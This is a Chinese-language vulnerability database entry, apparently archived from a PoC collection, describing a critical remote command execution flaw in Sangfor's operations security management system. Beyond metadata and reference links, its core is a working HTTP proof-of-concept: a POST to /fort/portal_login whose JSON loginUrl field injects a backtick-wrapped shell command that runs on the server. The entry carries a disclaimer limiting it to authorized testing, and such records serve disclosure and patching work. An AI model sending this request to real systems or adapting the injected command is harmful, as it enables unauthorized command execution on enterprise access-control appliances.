---
title: 深信服运维安全管理系统 portal_login 命令执行漏洞
cve: ''
severity: 严重
type: 远程命令执行
vendor: 深信服
product: 深信服运维安全管理系统
published: '2025-07-03 15:38:43'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/0ed12bc9-541c-4790-9032-fd906032a74b
biupoc_url: https://poc.biu.life/ti/dk5f3t4LRTxZdR7CoUMSht2g5_9ie85RNOoTF4FTW4GW2nlFnS8O94mZMEbH1F5z0UEFbVhQaqLGk5qeTuRF6w95amPRwL-jeRb-S2tpG_0dQfZ0bbgjMtIM6cc
references:
- https://www.sangfor.com.cn/sec_center/details/5802e177c6a84e1eb7389809936a13fc
- https://nvd.nist.gov/vuln/detail/CVE-2025-12916
- https://www.sentinelone.com/vulnerability-database/cve-2025-12916/
- https://vuldb.com/?id.331634
- https://mrxn.net/jswz/sangfor-osm-system-portal_login-rce.html
- https://github.com/master-abc/cve/issues/14
- https://vulners.com/cve/CVE-2025-12916
- https://gravity.vd.wiki/
- https://blog.csdn.net/murphysec/article/details/149082475
---

# 深信服运维安全管理系统 portal_login 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dk5f3t4LRTxZdR7CoUMSht2g5_9ie85RNOoTF4FTW4GW2nlFnS8O94mZMEbH1F5z0UEFbVhQaqLGk5qeTuRF6w95amPRwL-jeRb-S2tpG_0dQfZ0bbgjMtIM6cc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程命令执行
- **影响产品**：深信服运维安全管理系统
- **收录日期**：2025-07-03 15:38:43
- **PoC 状态**：Public

## 描述

命令执行漏洞是指攻击者通过构造特定的请求，使得服务器端执行非预期的命令，从而可能导致未授权的数据访问、权限提升、服务中断等严重后果。这种漏洞通常由于应用程序对用户输入的验证不充分或者对外部命令调用缺乏必要的安全控制而产生。

## PoC

```http
POST /fort/portal_login HTTP/1.1
Host: 
Content-Type: application/json

"{\"userName\":\"Bob\", \"loginUrl\":\"`id`\", \"role\": \"\", \"password\": \"123456789\"}" #
```

独立文件：[`pocs/2025/2025_深信服运维安全管理系统-portal-login-命令执行漏洞.http`](../../pocs/2025/2025_深信服运维安全管理系统-portal-login-命令执行漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/0ed12bc9-541c-4790-9032-fd906032a74b
- https://www.sangfor.com.cn/sec_center/details/5802e177c6a84e1eb7389809936a13fc
- https://nvd.nist.gov/vuln/detail/CVE-2025-12916
- https://www.sentinelone.com/vulnerability-database/cve-2025-12916/
- https://vuldb.com/?id.331634
- https://mrxn.net/jswz/sangfor-osm-system-portal_login-rce.html
- https://github.com/master-abc/cve/issues/14
- https://vulners.com/cve/CVE-2025-12916
- https://gravity.vd.wiki/
- https://blog.csdn.net/murphysec/article/details/149082475
